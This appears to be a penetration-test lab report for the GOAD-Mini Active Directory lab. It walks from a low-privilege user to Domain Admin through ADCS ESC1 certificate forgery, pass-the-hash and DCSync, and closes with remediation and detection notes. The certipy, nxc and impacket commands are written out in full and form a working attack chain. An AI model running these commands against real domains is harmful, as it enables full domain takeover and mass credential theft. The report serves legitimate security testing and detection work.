# Phase 5: Assumed Breach → Domain Admin via ADCS ESC1 (GOAD-Mini)

**Date:** Dec 23, 2026
**Attacker:** Kali, 192.168.56.100
**Target:** kingslanding.sevenkingdoms.local (192.168.56.10), CA `SEVENKINGDOMS-CA`
**Result:** 🏴 **Full domain compromise.** Ordinary domain user → Domain Administrator in 3 commands, no admin interaction.

## Attack path summary

```
jaime.lannister (Domain Users, weak password "cersei")
   │  enumerate ADCS templates (certipy find)
   ▼
ESC1 template: Enrollee Supplies Subject + Client Auth + Domain Users can enroll
   │  request cert with UPN = administrator@sevenkingdoms.local (certipy req)
   ▼
administrator.pfx
   │  PKINIT → TGT + NT hash (certipy auth)
   ▼
Pass-the-hash as Administrator → (Pwn3d!) on the DC
```

## Timeline

| Time (local) | Action | ATT&CK |
|---|---|---|
| Dec 23 ~09:14 | Starting credential chosen (assumed breach), see below | T1078.002 Valid Accounts: Domain |
| ~09:17 | Credential check: `[+] jaime.lannister:cersei`, no admin rights | T1078.002 |
| ~09:20 | Authenticated LDAP user enumeration (15 users) | T1087.002 |
| ~09:21 | Kerberoasting attempt: no SPN accounts | T1558.003 (failed) |
| ~09:33 | ADCS enumeration as jaime (certipy find): **ESC1 + ESC8 found** | T1649 (discovery) |
| ~09:40 | Certificate request with spoofed UPN (Request ID **3**) | **T1649** Steal or Forge Authentication Certificates |
| ~09:41 | PKINIT authentication as Administrator → TGT + NT hash | T1550.003 / T1649 |
| ~09:43 | Pass-the-hash as Administrator → `(Pwn3d!)` | **T1550.002** Use Alternate Authentication Material: Pass the Hash |

*(Timestamps are approximate and kept for the detection phase.)*

---

## 1. Starting point: assumed breach (disclosed)
Unauthenticated paths were exhausted in Phase 4 (no anonymous enumeration, no AS-REP roastable users, no username-as-password creds). Following standard internal-assessment practice, testing continued as **one low-privilege domain user**.

- **Source of the credential:** GOAD-Mini's lab config (`ad/GOAD-Mini/data/config.json`), read for **users, passwords and groups only**. The vulnerability sections were deliberately not read.
- **Chosen account:** `jaime.lannister`, groups: `Lannister` only (no admin groups).
- **Realism note:** jaime's password is `cersei`, another user's first name. A themed spray (character names as passwords, one attempt per account) could plausibly have recovered it, so this is a believable initial-access path.
- **Insider-knowledge disclosure:** the GOAD build log showed an `ESC1` template being installed. That only told me ADCS was worth checking. The vulnerability was **independently discovered** through enumeration as jaime (section 4).

**Side results from the config (hypothesis check):**
- **R5 confirmed:** `robert.baratheon` is in **Domain Admins + Protected Users**, as inferred from his `STATUS_ACCOUNT_RESTRICTION` NTLM error in Phase 4.
- Wordlist misses: `tyron.lannister` (not "tyrion"), `petyer.baelish` (not "petyr"), `joffrey.baratheon` (my list had "joffrey.lannister"). Lesson: format-based guessing finds most accounts but misses spelling exceptions.

## 2. Credential validation
```
nxc smb 192.168.56.10 -u jaime.lannister -p cersei
```
`[+] sevenkingdoms.local\jaime.lannister:cersei`, with **no `(Pwn3d!)`**, so a valid low-privilege user.

## 3. Authenticated enumeration
```
nxc ldap 192.168.56.10 -u jaime.lannister -p 'cersei' --users | tee recon/ldap-users.txt
impacket-GetUserSPNs sevenkingdoms.local/jaime.lannister:cersei -dc-ip 192.168.56.10 -request -outputfile loot/kerberoast.txt
```
- **15 domain users** enumerated (all 12 GOAD users plus Administrator, Guest, krbtgt, and `vagrant`).
- **Descriptions:** names only, no credentials or hints. **Control C7.**
- **`vagrant` account:** created by the Vagrant build box. Treated as a lab artifact. In a real environment a leftover provisioning account would be its own finding.
- **Kerberoasting:** `No entries found!`, no user accounts with SPNs. **Control C6.**

### Forensic artifact: the Phase 4 spray in the DC's own data
The `BadPW` column (`badPwdCount`) showed **1** for every sprayed account and **0** for every account not sprayed.
- This confirms the one-attempt-per-account discipline (nobody above 1).
- It's a detection signal: many accounts going 0 → 1 at once is a spray.

## 4. ADCS enumeration
```
certipy-ad find -u jaime.lannister@sevenkingdoms.local -p 'cersei' -dc-ip 192.168.56.10 -vulnerable -stdout | tee recon/certipy-vuln.txt
```
- 34 templates (12 enabled), **1 CA: `SEVENKINGDOMS-CA`** on kingslanding.

**CA `SEVENKINGDOMS-CA`: ESC8**
- Web Enrollment **HTTP: Enabled**, HTTPS: disabled. Enroll: Authenticated Users.
- Confirms recon finding R2 (`/certsrv` → 401).

**Template `ESC1`: ESC1**

| Setting | Value |
|---|---|
| Enabled | True |
| Enrollee Supplies Subject | **True** |
| Client Authentication / EKU | **True** / Client Authentication |
| Requires Manager Approval | **False** |
| Authorized Signatures Required | 0 |
| Enrollment Rights | **SEVENKINGDOMS\Domain Users** |
| Vulnerability | *Enrollee supplies subject and template allows client authentication.* |

**Meaning:** any domain user can request a login-capable certificate for **any** identity, and the CA issues it automatically.

## 5. Exploitation: ESC1 → Domain Admin

### 5a. Request a certificate as Administrator
```
certipy-ad req -u jaime.lannister@sevenkingdoms.local -p 'cersei' -dc-ip 192.168.56.10 -target kingslanding.sevenkingdoms.local -ca SEVENKINGDOMS-CA -template ESC1 -upn administrator@sevenkingdoms.local
```
- `Request ID is 3`, `Got certificate with UPN 'administrator@sevenkingdoms.local'`
- `Certificate has no object SID`. The certificate was still accepted (next step), so **strong certificate mapping (KB5014754) is not enforced** on this DC. **Finding F3.**
- Output: `administrator.pfx`

### 5b. Authenticate with the certificate (PKINIT)
```
certipy-ad auth -pfx administrator.pfx -dc-ip 192.168.56.10
```
- `Got TGT` → `administrator.ccache`
- `Got hash for 'administrator@sevenkingdoms.local'` (UnPAC-the-hash), giving the Administrator **NT hash**

### 5c. Prove domain admin
```
nxc smb 192.168.56.10 -u administrator -H <NT hash>
```
`[+] sevenkingdoms.local\administrator:<hash> (Pwn3d!)`, meaning **administrative access to the domain controller.**

---

## Findings (Phase 5)

| # | Finding | Severity | Evidence |
|---|---|---|---|
| F1 | **ADCS ESC1:** template `ESC1` lets Domain Users supply the subject on a client-auth certificate | **Critical** | certipy find; Administrator certificate issued (Request ID 3) |
| F2 | **ADCS ESC8:** Web Enrollment over HTTP with NTLM | High | certipy find; `/certsrv` 401 |
| F3 | Strong certificate mapping not enforced (cert without SID accepted) | High | `Certificate has no object SID` → TGT issued |
| F4 | Weak password: `jaime.lannister` uses another user's first name | High | Valid credential `cersei` |
| — | Lab artifact: `vagrant` provisioning account present | Info | LDAP user list |

**Controls observed:** C6 no Kerberoastable user accounts · C7 no credentials in descriptions.

## Remediation
- **F1:** On template `ESC1`, turn off *Supply in the request* (Enrollee Supplies Subject), **or** require CA manager approval, **or** restrict enrollment to a specific group that needs it. Audit all templates with `certipy find -vulnerable`.
- **F2:** Disable HTTP web enrollment, or require HTTPS with **Extended Protection for Authentication (EPA)**. Disable NTLM on the CA's IIS where possible.
- **F3:** Enforce strong certificate mapping: patch the DC and set `StrongCertificateBindingEnforcement = 2`.
- **F4:** Password policy with a banned-word list (names, org-specific terms), or Entra Password Protection / a third-party filter. MFA for interactive logins.

## Detection notes (for the detection phase)
- **Certificate request with a mismatched subject:** CA events **4886** (request received) / **4887** (issued) show requester `jaime.lannister` but a SAN/UPN of `administrator`. Requires **Audit Certification Services** to be enabled on the CA.
- **PKINIT logon as Administrator from Kali's IP:** event **4768** with certificate information fields filled in (Certificate Issuer Name / Serial / Thumbprint), for an account that normally logs in with a password.
- **Pass-the-hash:** event **4624** logon type 3, NTLM, Administrator, from 192.168.56.100.
- **Request ID 3** in the CA database (`certutil -view`) is direct evidence of the forged certificate.

## 6. Full credential compromise: DCSync
As Domain Admin, abused replication rights to pull all domain hashes (the standard proof of total compromise).
```
impacket-secretsdump sevenkingdoms.local/administrator@192.168.56.10 -hashes :<NT hash> -just-dc -outputfile loot/ntds
```
- Authenticated via pass-the-hash (no password), replicated NTDS.dit.
- Recovered every account's NT hash **including krbtgt**, which enables golden-ticket forgery (T1558.001) and persistent domain control.
- **ATT&CK:** T1003.006 (OS Credential Dumping: DCSync).

**Finding F5 (Critical):** any Domain Admin compromise leads directly to full domain hash extraction; the krbtgt hash enables long-term persistence that survives password resets of individual users (krbtgt must be rotated **twice** to remediate).

**Detection note:** DCSync shows as event **4662** on the DC with replication GUIDs (`DS-Replication-Get-Changes` / `-All`: `1131f6aa-...` / `1131f6ad-...`) from a source that is **not** a domain controller (here, Kali 192.168.56.100). One of the cleanest, highest-value detections to build.

## Loot hygiene
- `administrator.pfx` / `administrator.ccache` / `loot/ntds.*` are credentials — kept in `loot/` and **never committed** (see `.gitignore`).
